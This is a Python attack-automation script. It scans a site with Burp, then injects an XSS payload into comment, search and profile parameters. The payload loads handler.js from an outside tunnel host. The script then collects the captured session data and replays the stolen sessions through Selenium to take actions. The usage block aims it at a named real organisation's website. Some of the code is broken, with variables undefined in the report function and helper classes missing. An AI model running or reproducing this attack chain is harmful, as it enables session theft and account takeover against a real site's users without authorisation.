# complete_attack_automation.py - Integrate everything
import json
import time
import subprocess
import requests
from threading import Thread

class CompleteAttackAutomation:
    def __init__(self):
        self.burp = BurpAutomation()
        self.stealth = StealthReceiver()
        self.exploit = None
        self.captured_data = {}
        
    def run_full_attack(self, target_url):
        """Run complete attack chain"""
        
        # Phase 1: XSS Testing with Burp
        print("[+] Phase 1: XSS Testing with Burp")
        scan_id = self.burp.start_scan(target_url)
        results = self.burp.monitor_scan(scan_id)
        
        if results.get('vulnerabilities'):
            print(f"[+] Found {len(results['vulnerabilities'])} vulnerabilities")
            
            # Phase 2: Deploy XSS payload
            print("[+] Phase 2: Deploying XSS payload")
            self.deploy_payload(target_url)
            
            # Phase 3: Start stealth listener
            print("[+] Phase 3: Starting stealth listener")
            Thread(target=self.stealth.run, daemon=True).start()
            
            # Phase 4: Wait for captures
            print("[+] Phase 4: Waiting for captures...")
            time.sleep(30)
            self.captured_data = self.get_captures()
            
            # Phase 5: Auto-exploitation
            print("[+] Phase 5: Auto-exploitation")
            self.exploit = SessionReuseExploit(self.captured_data)
            self.exploit.setup_selenium()
            self.exploit.replay_sessions()
            self.exploit.execute_actions()
            
            print("[+] Attack complete!")
            return self.captured_data
        
        return None
    
    def deploy_payload(self, target_url):
        """Deploy XSS payload to target"""
        payload = """
        <script src='https://unks.loca.lt/handler.js'></script>
        """
        
        # Try different injection points
        injection_points = [
            f'{target_url}/comment?text={payload}',
            f'{target_url}/search?q={payload}',
            f'{target_url}/profile?bio={payload}'
        ]
        
        for point in injection_points:
            try:
                requests.get(point)
                print(f"[+] Deployed payload to {point}")
            except:
                pass
    
    def get_captures(self):
        """Retrieve captured data"""
        try:
            with open('captured_data.json', 'r') as f:
                return json.load(f)
        except:
            return {}
    
    def generate_report(self):
        """Generate attack report"""
        report = {
            'timestamp': time.time(),
            'target': target_url,
            'captured_data': self.captured_data,
            'vulnerabilities': results.get('vulnerabilities', []),
            'actions_taken': self.exploit.actions_taken
        }
        
        with open('attack_report.json', 'w') as f:
            json.dump(report, f, indent=2)
        
        print("[+] Report saved to attack_report.json")
        return report

# Usage
if __name__ == '__main__':
    attack = CompleteAttackAutomation()
    target_url = 'https://www.kcaa.or.ke'
    results = attack.run_full_attack(target_url)
    attack.generate_report()
